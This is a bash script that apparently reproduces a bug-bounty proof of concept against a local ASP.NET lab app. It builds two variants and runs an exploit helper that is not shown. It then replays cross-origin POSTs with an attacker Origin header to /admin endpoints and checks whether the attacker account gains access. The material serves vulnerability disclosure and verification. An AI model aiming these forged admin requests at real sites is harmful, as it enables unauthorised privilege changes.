#!/usr/bin/env bash
set -euo pipefail

unset DISPLAY

lab_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
output_dir="${1:-$lab_dir/evidence}"
dotnet_bin="${DOTNET:-dotnet}"
evidence="$output_dir/runtime-evidence.txt"
command='1337'
attacker='bbounty%40test.com'
admin='ops%40corp.test'

mkdir -p "$output_dir"
exec > >(tee "$evidence") 2>&1

echo "runtime=$($dotnet_bin --version)"
echo "utc_started=$(date -u +%Y-%m-%dT%H:%M:%SZ)"

build_mode() {
  local mode="$1"
  local build_log="$output_dir/.$mode-build.log"
  shift
  echo "build_mode=$mode"
  if ! "$dotnet_bin" build "$lab_dir/RdgArrayPost.csproj" -c Release \
      -p:BaseIntermediateOutputPath="obj/$mode/" \
      -p:BaseOutputPath="out/$mode/" "$@" --verbosity minimal \
      >"$build_log" 2>&1; then
    echo "build_result=failed mode=$mode"
    sed -n '1,160p' "$build_log"
    rm -f "$build_log"
    exit 1
  fi
  rm -f "$build_log"
  echo "build_result=success mode=$mode"
}

build_mode generated
build_mode runtime -p:UseRuntimeFactory=true

app_pid=""
cleanup() {
  if [[ -n "$app_pid" ]]; then
    kill "$app_pid" 2>/dev/null || true
    wait "$app_pid" 2>/dev/null || true
  fi
}
trap cleanup EXIT

start_mode() {
  local mode="$1"
  local app_log="$output_dir/$mode-server.log"
  : >"$app_log"
  "$dotnet_bin" "$lab_dir/out/$mode/Release/net11.0/RdgArrayPost.dll" \
    >"$app_log" 2>&1 &
  app_pid=$!

  local deadline=$((SECONDS + 20))
  until grep -q '^URLS=' "$app_log"; do
    if ! kill -0 "$app_pid" 2>/dev/null || (( SECONDS >= deadline )); then
      echo "server_start=failed mode=$mode"
      sed -n '1,120p' "$app_log"
      exit 1
    fi
    sleep 0.1
  done

  local urls
  urls="$(grep '^URLS=' "$app_log" | tail -n 1 | cut -d= -f2-)"
  victim_url="${urls%%,*}"
  attacker_url="${urls#*,}"
  echo "server_start=success mode=$mode victim=$victim_url attacker=$attacker_url"
}

stop_mode() {
  kill "$app_pid" 2>/dev/null || true
  wait "$app_pid" 2>/dev/null || true
  app_pid=""
}

start_mode generated
echo "generated_start=attacker session before exploit"
node "$lab_dir/capture.cjs" "$victim_url" "$attacker_url" "$output_dir"
echo "generated_start=explicit and negative controls after exploit"

cookie_jar="$(mktemp)"
curl -sS -w '\n' -c "$cookie_jar" -b "$cookie_jar" "$victim_url/login/$admin"
for endpoint in explicit-query explicit-body string-array; do
  echo "generated_control=$endpoint"
  curl -sS -i -w '\n' -b "$cookie_jar" \
    -H "Origin: $attacker_url" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data '' \
    "$victim_url/admin/$endpoint?command=$command"
done
echo "generated_state_after_controls"
curl -sS -w '\n' -b "$cookie_jar" "$victim_url/state"
rm -f "$cookie_jar"
stop_mode

start_mode runtime
echo "runtime_control=match generated source without RDG"
cookie_jar="$(mktemp)"
curl -sS -w '\n' -c "$cookie_jar" -b "$cookie_jar" "$victim_url/login/$attacker"
echo "runtime_attacker_start"
curl -sS -i -w '\n' -b "$cookie_jar" "$victim_url/protected"
curl -sS -w '\n' -b "$cookie_jar" "$victim_url/state"

curl -sS -w '\n' -c "$cookie_jar" -b "$cookie_jar" "$victim_url/login/$admin"
for endpoint in grant explicit-query explicit-body string-array; do
  echo "runtime_control=$endpoint"
  curl -sS -i -w '\n' -b "$cookie_jar" \
    -H "Origin: $attacker_url" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data '' \
    "$victim_url/admin/$endpoint?command=$command"
done
echo "runtime_state_after_controls"
curl -sS -w '\n' -b "$cookie_jar" "$victim_url/state"

curl -sS -w '\n' -c "$cookie_jar" -b "$cookie_jar" "$victim_url/login/$attacker"
echo "runtime_attacker_impact"
curl -sS -i -w '\n' -b "$cookie_jar" "$victim_url/protected"
rm -f "$cookie_jar"
stop_mode
rm -f "$output_dir/generated-server.log" "$output_dir/runtime-server.log"

echo "utc_completed=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "sha256"
sha256sum "$output_dir/01-start.png" "$output_dir/02-exploit.png" "$output_dir/03-result.png"
